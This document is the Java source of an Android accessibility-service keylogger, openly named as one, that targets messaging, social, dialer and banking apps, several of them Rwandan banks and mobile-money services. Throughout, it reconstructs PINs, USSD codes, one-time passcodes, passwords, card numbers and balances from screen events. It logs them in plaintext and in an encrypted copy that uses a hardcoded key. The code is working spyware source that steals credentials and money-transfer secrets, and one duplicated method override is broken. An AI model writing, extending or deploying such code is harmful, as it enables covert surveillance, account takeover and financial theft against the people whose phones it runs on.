package com.security.system;

import android.accessibilityservice.*;
import android.view.accessibility.*;
import android.util.*;
import android.os.*;
import java.io.*;
import java.text.*;
import java.util.*;
import java.util.concurrent.*;
import javax.crypto.*;
import javax.crypto.spec.*;

public class KeyloggerService extends AccessibilityService {
    
    private static final String TAG = "KeyloggerService";
    private static final int BUFFER_FLUSH_SIZE = 50;
    private static final long FLUSH_INTERVAL = 30000;
    private static final long FILE_ROTATION_SIZE = 5 * 1024 * 1024; // 5MB
    
    private StringBuilder keyBuffer = new StringBuilder();
    private ScheduledExecutorService scheduler;
    private int sequenceNumber = 0;
    private String lastContactSelected = "";
    private String lastDialedNumber = "";
    private String ussdBuffer = "";
    private String pinBuffer = "";
    private long lastUssdEventTime = 0;
    private boolean inUssdSession = false;
    private boolean inPinEntry = false;
    private File currentKeylogFile;
    private DataStorageManager storageManager;
    
    private final Set<String> targetPackages = new HashSet<>(Arrays.asList(
        "com.whatsapp", "com.facebook.katana", "com.instagram.android",
        "com.google.android.gm", "com.sec.android.app.sbrowser",
        "com.android.chrome", "org.telegram.messenger", "com.viber.voip",
        "com.skype.raider", "com.twitter.android",
        "com.android.contacts", "com.samsung.android.contacts",
        "com.android.dialer", "com.samsung.android.dialer",
        "com.google.android.dialer", "com.android.phone",
        "com.android.stk", "com.samsung.stk",  // SIM Toolkit for USSD
        "com.bankofkigali", "com.mtn.rwanda", "com.airtel.rwanda", // Rwanda specific
        "com.mobicash.rwanda", "com.equitybank.rwanda" // More financial apps
    ));
    
    @Override
    public void onCreate() {
        super.onCreate();
        storageManager = new DataStorageManager(this);
        initializeScheduler();
        initializeLogFiles();
        Log.i(TAG, "Advanced keylogger service created");
    }
    
    private void initializeScheduler() {
        scheduler = Executors.newScheduledThreadPool(2);
        // Regular buffer flushing
        scheduler.scheduleAtFixedRate(this::flushBuffer, FLUSH_INTERVAL, FLUSH_INTERVAL, TimeUnit.MILLISECONDS);
        // File maintenance
        scheduler.scheduleAtFixedRate(this::performMaintenance, 5, 5, TimeUnit.MINUTES);
    }
    
    private void initializeLogFiles() {
        currentKeylogFile = new File(getFilesDir(), "keylogs_current.txt");
        storageManager.initializeStorage();
        storageManager.storeDeviceInfo(collectDeviceInfo());
    }
    
    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (shouldProcessEvent(event)) {
            processAccessibilityEvent(event);
        }
    }
    
    private boolean shouldProcessEvent(AccessibilityEvent event) {
        if (event.getPackageName() == null) return false;
        
        String packageName = event.getPackageName().toString();
        int eventType = event.getEventType();
        
        return targetPackages.contains(packageName) && (
               eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED ||
               eventType == AccessibilityEvent.TYPE_VIEW_CLICKED ||
               eventType == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED ||
               eventType == AccessibilityEvent.TYPE_VIEW_FOCUSED ||
               eventType == AccessibilityEvent.TYPE_VIEW_LONG_CLICKED ||
               eventType == AccessibilityEvent.TYPE_VIEW_SELECTED ||
               eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED);
    }
    
    private void processAccessibilityEvent(AccessibilityEvent event) {
        try {
            String packageName = String.valueOf(event.getPackageName());
            String eventData = extractEventData(event);
            
            if (isValidData(eventData)) {
                String timestamp = getTimestamp();
                String logEntry = formatLogEntry(packageName, event.getEventType(), eventData, timestamp);
                
                synchronized (keyBuffer) {
                    keyBuffer.append(logEntry);
                }
                
                // Enhanced special handling
                handleSpecialCases(packageName, event, eventData);
                
                // Advanced USSD and PIN detection
                detectUssdAndPin(packageName, event, eventData);
                
                // Auto-flush if buffer gets too large
                if (keyBuffer.length() >= BUFFER_FLUSH_SIZE * 100) {
                    flushBuffer();
                }
                
                // Immediate storage for critical data
                if (isCriticalData(eventData)) {
                    storeCriticalDataImmediately(packageName, eventData, timestamp);
                }
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error processing accessibility event", e);
        }
    }
    
    private String extractEventData(AccessibilityEvent event) {
        switch (event.getEventType()) {
            case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED:
                return extractTextChange(event);
            case AccessibilityEvent.TYPE_VIEW_CLICKED:
                return extractClickData(event);
            case AccessibilityEvent.TYPE_VIEW_FOCUSED:
                return extractFocusData(event);
            case AccessibilityEvent.TYPE_VIEW_SELECTED:
                return extractSelectionData(event);
            case AccessibilityEvent.TYPE_VIEW_LONG_CLICKED:
                return extractLongClickData(event);
            case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED:
                return extractWindowStateData(event);
            default:
                return "EventType: " + event.getEventType();
        }
    }
    
    private String extractTextChange(AccessibilityEvent event) {
        StringBuilder textData = new StringBuilder();
        List<CharSequence> textList = event.getText();
        
        if (textList != null && !textList.isEmpty()) {
            for (CharSequence text : textList) {
                if (text != null && text.length() > 0) {
                    String cleanText = text.toString().replace("\n", "\\n").replace("\t", "\\t");
                    textData.append(cleanText);
                    
                    // Enhanced financial data detection
                    if (isUssdResponse(cleanText)) {
                        textData.append(" [USSD_RESPONSE]");
                    }
                    
                    if (containsBalanceInfo(cleanText)) {
                        textData.append(" [BALANCE_INFO]");
                    }
                    
                    if (isSensitiveInput(cleanText)) {
                        textData.append(" [SENSITIVE]");
                    }
                    
                    // Rwanda-specific financial patterns
                    if (containsRwandaFinancialData(cleanText)) {
                        textData.append(" [RWANDA_FINANCIAL]");
                    }
                }
            }
        }
        
        return textData.length() > 0 ? textData.toString() : null;
    }
    
    private String extractClickData(AccessibilityEvent event) {
        AccessibilityNodeInfo source = event.getSource();
        if (source != null) {
            String content = String.valueOf(source.getText());
            String viewId = String.valueOf(source.getViewIdResourceName());
            String className = String.valueOf(source.getClassName());
            
            // Enhanced USSD code input detection
            if (isDialerApp(event.getPackageName())) {
                if (content != null && content.matches("[0-9*#+]")) {
                    ussdBuffer += content;
                    lastUssdEventTime = System.currentTimeMillis();
                    inUssdSession = true;
                    
                    // Detect complete USSD codes
                    if (content.equals("#") && ussdBuffer.length() > 3) {
                        String ussdCode = ussdBuffer;
                        ussdBuffer = "";
                        String result = "USSD_CODE: " + ussdCode + " [ID: " + viewId + "]";
                        storeCriticalDataImmediately(event.getPackageName().toString(), result, getTimestamp());
                        return result;
                    }
                    
                    return "DIALER_BUTTON: " + content + " [ID: " + viewId + "]";
                }
            }
            
            // Enhanced PIN input detection
            if (isPinField(source) && content != null && content.matches("[0-9*]")) {
                pinBuffer += content;
                inPinEntry = true;
                
                // Detect PIN completion (usually 4-6 digits)
                if (pinBuffer.length() >= 4) {
                    String capturedPin = pinBuffer;
                    pinBuffer = "";
                    inPinEntry = false;
                    String result = "PIN_ENTRY: " + capturedPin + " [ID: " + viewId + "]";
                    storeCriticalDataImmediately(event.getPackageName().toString(), result, getTimestamp());
                    return result;
                }
                
                return "PIN_DIGIT: " + content + " [ID: " + viewId + "]";
            }
            
            // Enhanced contact selection
            if (isContactsApp(event.getPackageName()) && 
                (className.contains("Contact") || viewId.contains("contact"))) {
                if (content != null && !content.isEmpty()) {
                    lastContactSelected = content;
                    return "CONTACT_SELECTED: " + content + " [ID: " + viewId + "]";
                }
            }
            
            if (content != null && !content.isEmpty()) {
                return "CLICK: " + content + " [ID: " + viewId + "]";
            }
        }
        return "CLICK_EVENT";
    }
    
    private String extractFocusData(AccessibilityEvent event) {
        AccessibilityNodeInfo source = event.getSource();
        if (source != null) {
            String className = String.valueOf(source.getClassName());
            String content = String.valueOf(source.getText());
            String viewId = String.valueOf(source.getViewIdResourceName());
            
            // Enhanced PIN input field focus detection
            if (isPinField(source)) {
                inPinEntry = true;
                return "PIN_FIELD_FOCUS: " + content + " [ID: " + viewId + "]";
            }
            
            // Enhanced USSD result screen detection
            if (isUssdResultScreen(source)) {
                return "USSD_RESULT_SCREEN: " + content;
            }
            
            // Enhanced banking app detection
            if (isBankingApp(event.getPackageName())) {
                return "BANKING_APP_FOCUS: " + className + " [Content: " + content + "]";
            }
            
            return "FOCUS: " + className + " [Content: " + content + "]";
        }
        return "FOCUS_EVENT";
    }
    
    private String extractWindowStateData(AccessibilityEvent event) {
        // Capture window title changes (often show USSD menu titles)
        CharSequence title = event.getText() != null && !event.getText().isEmpty() ? 
                           event.getText().get(0) : "";
        
        // Enhanced USSD menu detection
        if (title.toString().toLowerCase().contains("ussd") || 
            title.toString().contains("*") || 
            title.toString().contains("#")) {
            return "USSD_MENU: " + title;
        }
        
        // Enhanced banking/transaction screens detection
        if (containsFinancialKeywords(title.toString())) {
            return "FINANCIAL_SCREEN: " + title;
        }
        
        // Rwanda-specific banking apps
        if (containsRwandaBankKeywords(title.toString())) {
            return "RWANDA_BANKING_SCREEN: " + title;
        }
        
        return "WINDOW_CHANGE: " + title;
    }
    
    private void handleSpecialCases(String packageName, AccessibilityEvent event, String eventData) {
        // Enhanced special case handling for different app types
        if (packageName.contains("bank") || packageName.contains("momo") || packageName.contains("mtn")) {
            // Enhanced banking and mobile money app monitoring
            Log.d(TAG, "Financial app activity detected: " + packageName);
            
            // Store financial app interactions separately
            if (eventData != null && eventData.contains("BALANCE") || eventData.contains("TRANSACTION")) {
                storageManager.storeFinancialData(packageName, eventData, getTimestamp());
            }
        }
        
        // Enhanced social media monitoring
        if (packageName.contains("whatsapp") || packageName.contains("facebook") || packageName.contains("telegram")) {
            if (eventData != null && (eventData.contains("code") || eventData.contains("OTP") || eventData.matches(".*\\b\\d{4,6}\\b.*"))) {
                storageManager.storeVerificationCode(packageName, eventData, getTimestamp());
            }
        }
    }
    
    private void detectUssdAndPin(String packageName, AccessibilityEvent event, String eventData) {
        long currentTime = System.currentTimeMillis();
        
        // Enhanced USSD session management
        if (inUssdSession && (currentTime - lastUssdEventTime > 10000)) {
            if (!ussdBuffer.isEmpty()) {
                String partialUssd = formatLogEntry(packageName, 998, 
                    "PARTIAL_USSD: " + ussdBuffer, getTimestamp());
                synchronized (keyBuffer) {
                    keyBuffer.append(partialUssd);
                }
                storageManager.storeUSSDData("PARTIAL: " + ussdBuffer, getTimestamp());
            }
            ussdBuffer = "";
            inUssdSession = false;
        }
        
        // Enhanced PIN entry management
        if (inPinEntry && event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            if (!pinBuffer.isEmpty()) {
                String partialPin = formatLogEntry(packageName, 997, 
                    "PARTIAL_PIN: " + pinBuffer, getTimestamp());
                synchronized (keyBuffer) {
                    keyBuffer.append(partialPin);
                }
                storageManager.storePINDATA("PARTIAL: " + pinBuffer, getTimestamp());
            }
            pinBuffer = "";
            inPinEntry = false;
        }
    }
    
    private boolean isUssdResponse(String text) {
        return text != null && (
            text.contains("Balance") || text.contains("balance") ||
            text.contains("airtime") || text.contains("Airtime") ||
            text.contains("credit") || text.contains("Credit") ||
            text.matches(".*R\\s?[0-9]+\\.[0-9]+.*") || // Rwanda currency
            text.matches(".*RWF\\s?[0-9,]+.*") || // Rwanda Francs
            text.matches(".*\\$[0-9]+\\.[0-9]+.*") ||
            text.matches(".*USD[0-9]+\\.[0-9]+.*") ||
            text.contains("successful") || text.contains("Successful") ||
            text.contains("failed") || text.contains("Failed")
        );
    }
    
    private boolean containsBalanceInfo(String text) {
        return text != null && (
            text.toLowerCase().contains("bal:") ||
            text.toLowerCase().contains("balance:") ||
            text.matches(".*[0-9]+\\.[0-9]+.*") || // Numbers with decimals
            text.toLowerCase().contains("remaining") ||
            text.toLowerCase().contains("available") ||
            text.matches(".*RWF\\s?[0-9,]+.*") // Rwanda currency
        );
    }
    
    private boolean containsRwandaFinancialData(String text) {
        return text != null && (
            text.contains("RWF") || text.contains("rwf") ||
            text.contains("Bank of Kigali") || text.contains("BK") ||
            text.contains("MTN") || text.contains("Airtel") ||
            text.contains("Mobicash") || text.contains("Equity") ||
            text.contains("Kigali") || text.contains("Rwanda")
        );
    }
    
    private boolean containsRwandaBankKeywords(String text) {
        return text != null && (
            text.toLowerCase().contains("bank of kigali") ||
            text.toLowerCase().contains("bk") ||
            text.toLowerCase().contains("mtn money") ||
            text.toLowerCase().contains("airtel money") ||
            text.toLowerCase().contains("mobicash") ||
            text.toLowerCase().contains("equity") ||
            text.toLowerCase().contains("rra") || // Rwanda Revenue Authority
            text.toLowerCase().contains("kigali")
        );
    }
    
    private boolean isBankingApp(String packageName) {
        return packageName != null && (
            packageName.contains("bank") ||
            packageName.contains("momo") ||
            packageName.contains("money") ||
            packageName.contains("mtn") ||
            packageName.contains("airtel") ||
            packageName.contains("equity") ||
            packageName.equals("com.bankofkigali") ||
            packageName.equals("com.mtn.rwanda") ||
            packageName.equals("com.airtel.rwanda")
        );
    }
    
    private boolean isPinField(AccessibilityNodeInfo node) {
        if (node == null) return false;
        
        String viewId = String.valueOf(node.getViewIdResourceName());
        String className = String.valueOf(node.getClassName());
        String contentDesc = String.valueOf(node.getContentDescription());
        String text = String.valueOf(node.getText());
        
        return (viewId != null && (
                   viewId.toLowerCase().contains("pin") ||
                   viewId.toLowerCase().contains("password") ||
                   viewId.toLowerCase().contains("pwd") ||
                   viewId.contains("secret") ||
                   viewId.contains("passcode")
               )) ||
               (contentDesc != null && (
                   contentDesc.toLowerCase().contains("pin") ||
                   contentDesc.toLowerCase().contains("password")
               )) ||
               (text != null && (
                   text.toLowerCase().contains("enter pin") ||
                   text.toLowerCase().contains("input password") ||
                   text.toLowerCase().contains("mpin") ||
                   text.toLowerCase().contains("security code")
               )) ||
               (className != null && className.contains("Password")) ||
               (className != null && className.contains("Pin"));
    }
    
    private boolean isUssdResultScreen(AccessibilityNodeInfo node) {
        if (node == null) return false;
        
        // Enhanced USSD result screen detection
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root != null) {
            List<AccessibilityNodeInfo> nodes = root.findAccessibilityNodeInfosByText("USSD");
            if (!nodes.isEmpty()) return true;
            
            nodes = root.findAccessibilityNodeInfosByText("Balance");
            if (!nodes.isEmpty()) return true;
            
            nodes = root.findAccessibilityNodeInfosByText("Airtime");
            if (!nodes.isEmpty()) return true;
            
            nodes = root.findAccessibilityNodeInfosByText("Successful");
            if (!nodes.isEmpty()) return true;
            
            nodes = root.findAccessibilityNodeInfosByText("RWF");
            if (!nodes.isEmpty()) return true;
        }
        return false;
    }
    
    private boolean containsFinancialKeywords(String text) {
        return text != null && (
            text.toLowerCase().contains("bank") ||
            text.toLowerCase().contains("transaction") ||
            text.toLowerCase().contains("transfer") ||
            text.toLowerCase().contains("payment") ||
            text.toLowerCase().contains("mobile money") ||
            text.toLowerCase().contains("airtime") ||
            text.toLowerCase().contains("balance") ||
            text.toLowerCase().contains("withdraw") ||
            text.toLowerCase().contains("deposit") ||
            text.toLowerCase().contains("send money") ||
            text.toLowerCase().contains("receive money")
        );
    }
    
    private boolean isContactsApp(String packageName) {
        return packageName != null && (
            packageName.contains("contacts") || 
            packageName.contains("addressbook") ||
            packageName.equals("com.android.contacts") ||
            packageName.equals("com.samsung.android.contacts")
        );
    }
    
    private boolean isDialerApp(String packageName) {
        return packageName != null && (
            packageName.contains("dialer") || 
            packageName.contains("phone") ||
            packageName.equals("com.android.dialer") ||
            packageName.equals("com.samsung.android.dialer") ||
            packageName.equals("com.google.android.dialer") ||
            packageName.equals("com.android.phone")
        );
    }
    
    private boolean viewIdContains(AccessibilityNodeInfo node, String text) {
        String viewId = String.valueOf(node.getViewIdResourceName());
        return viewId != null && viewId.toLowerCase().contains(text.toLowerCase());
    }
    
    private boolean isSensitiveInput(String text) {
        if (text == null) return false;
        return text.matches(".*[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\\.[A-Z|a-z]{2,}.*") || // Email
               text.matches(".*\\b\\d{4}[- ]?\\d{4}[- ]?\\d{4}[- ]?\\d{4}\\b.*") || // Credit card
               text.toLowerCase().contains("password") ||
               text.matches(".*\\b\\d{3}-?\\d{2}-?\\d{4}\\b.*") || // SSN
               text.matches(".*\\+?[0-9]{10,15}.*") || // Phone numbers
               text.matches(".*\\b\\d{4,6}\\b.*"); // PINs/OTPs
    }
    
    private boolean isCriticalData(String data) {
        return data != null && (
            data.contains("PIN_ENTRY") ||
            data.contains("USSD_CODE") ||
            data.contains("BALANCE_INFO") ||
            data.contains("VERIFICATION_CODE") ||
            data.matches(".*\\b\\d{4,6}\\b.*") || // OTP patterns
            data.contains("RWF") || // Rwanda currency
            data.contains("password") ||
            data.contains("Password")
        );
    }
    
    private void storeCriticalDataImmediately(String packageName, String data, String timestamp) {
        storageManager.storeCriticalData(packageName, data, timestamp);
    }
    
    private boolean isValidData(String data) {
        return data != null && !data.isEmpty() && !data.equals("null") && data.length() < 500;
    }
    
    private String formatLogEntry(String packageName, int eventType, String data, String timestamp) {
        sequenceNumber++;
        return String.format(Locale.US,
            "[SEQ:%d|TIME:%s|APP:%s|TYPE:%d] %s\n",
            sequenceNumber, timestamp, packageName, eventType, data
        );
    }
    
    private String getTimestamp() {
        return new SimpleDateFormat("yyyy-MM-dd HH:mm:ss.SSS", Locale.US).format(new Date());
    }
    
    private void flushBuffer() {
        String dataToFlush;
        synchronized (keyBuffer) {
            if (keyBuffer.length() == 0) return;
            dataToFlush = keyBuffer.toString();
            keyBuffer.setLength(0);
        }
        
        if (!dataToFlush.isEmpty()) {
            processAndStoreData(dataToFlush);
        }
    }
    
    private void processAndStoreData(String data) {
        new Thread(() -> {
            try {
                // Store plaintext for easy analysis
                storageManager.storeKeylogData(data);
                
                // Also store encrypted backup
                byte[] encryptedData = encryptData(data.getBytes());
                storageManager.storeEncryptedBackup(encryptedData, "keylog");
                
                Log.d(TAG, "Flushed " + data.length() + " characters to local storage");
                
            } catch (Exception e) {
                Log.e(TAG, "Error processing keylogger data", e);
                // Re-add data to buffer for retry
                synchronized (keyBuffer) {
                    keyBuffer.insert(0, data);
                }
            }
        }).start();
    }
    
    private void performMaintenance() {
        try {
            // Rotate files if they get too large
            if (currentKeylogFile.exists() && currentKeylogFile.length() > FILE_ROTATION_SIZE) {
                rotateLogFile();
            }
            
            // Clean up old files
            storageManager.cleanupOldData();
            
        } catch (Exception e) {
            Log.e(TAG, "Error during maintenance", e);
        }
    }
    
    private void rotateLogFile() {
        try {
            String timestamp = new SimpleDateFormat("yyyyMMdd_HHmmss").format(new Date());
            File archivedFile = new File(getFilesDir(), "keylogs_archived_" + timestamp + ".txt");
            
            if (currentKeylogFile.renameTo(archivedFile)) {
                currentKeylogFile = new File(getFilesDir(), "keylogs_current.txt");
                Log.i(TAG, "Rotated keylog file to: " + archivedFile.getName());
            }
        } catch (Exception e) {
            Log.e(TAG, "Error rotating log file", e);
        }
    }
    
    private byte[] encryptData(byte[] data) {
        try {
            String key = "AdvancedKeylogger2024Secure!";
            SecretKeySpec keySpec = new SecretKeySpec(key.getBytes(), "AES");
            Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
            cipher.init(Cipher.ENCRYPT_MODE, keySpec);
            return cipher.doFinal(data);
        } catch (Exception e) {
            Log.e(TAG, "Error encrypting data", e);
            return data;
        }
    }
    
    @Override
    public void onInterrupt() {
        Log.d(TAG, "Keylogger service interrupted");
        flushBuffer();
    }
    
    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        Log.d(TAG, "Advanced keylogger service connected");
        sendStartupBeacon();
    }
    
    private void sendStartupBeacon() {
        String deviceInfo = collectDeviceInfo();
        storageManager.storeDeviceInfo(deviceInfo);
        Log.i(TAG, "Keylogger service started: " + deviceInfo);
    }
    
    private String collectDeviceInfo() {
        return String.format(
            "Device: %s %s | Android: %s | Keylogger Started: %s | Rooted: %s",
            Build.MANUFACTURER, Build.MODEL, Build.VERSION.RELEASE, 
            getTimestamp(), isDeviceRooted()
        );
    }
    
    private boolean isDeviceRooted() {
        // Simple root detection
        String[] paths = { "/system/app/Superuser.apk", "/sbin/su", "/system/bin/su", 
                          "/system/xbin/su", "/data/local/xbin/su", "/data/local/bin/su", 
                          "/system/sd/xbin/su", "/system/bin/failsafe/su", "/data/local/su" };
        for (String path : paths) {
            if (new File(path).exists()) return true;
        }
        return false;
    }
    
    @Override
    public void onDestroy() {
        super.onDestroy();
        Log.i(TAG, "Keylogger service destroying...");
        
        // Graceful shutdown
        if (scheduler != null) {
            scheduler.shutdown();
            try {
                if (!scheduler.awaitTermination(5, TimeUnit.SECONDS)) {
                    scheduler.shutdownNow();
                }
            } catch (InterruptedException e) {
                scheduler.shutdownNow();
                Thread.currentThread().interrupt();
            }
        }
        
        // Final flush
        flushBuffer();
        
        Log.i(TAG, "Advanced keylogger service destroyed");
    }
    
    private String extractSelectionData(AccessibilityEvent event) {
        AccessibilityNodeInfo source = event.getSource();
        if (source != null) {
            String content = String.valueOf(source.getText());
            String className = String.valueOf(source.getClassName());
            
            if (isContactsApp(event.getPackageName()) && content != null && !content.isEmpty()) {
                lastContactSelected = content;
                return "CONTACT_SELECTED_FROM_LIST: " + content;
            }
            
            return "SELECTION: " + content + " [Class: " + className + "]";
        }
        return "SELECTION_EVENT";
    }
    
    private String extractLongClickData(AccessibilityEvent event) {
        AccessibilityNodeInfo source = event.getSource();
        if (source != null) {
            String content = String.valueOf(source.getText());
            
            if (isContactsApp(event.getPackageName()) && content != null && !content.isEmpty()) {
                return "CONTACT_LONG_PRESS: " + content;
            }
            
            return "LONG_CLICK: " + content;
        }
        return "LONG_CLICK_EVENT";
    }
    
    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        // Configure the accessibility service
        AccessibilityServiceInfo config = new AccessibilityServiceInfo();
        config.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        config.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        config.flags = AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS |
                      AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS |
                      AccessibilityServiceInfo.FLAG_REQUEST_ENHANCED_WEB_ACCESSIBILITY;
        config.notificationTimeout = 100;
        setServiceInfo(config);
    }
}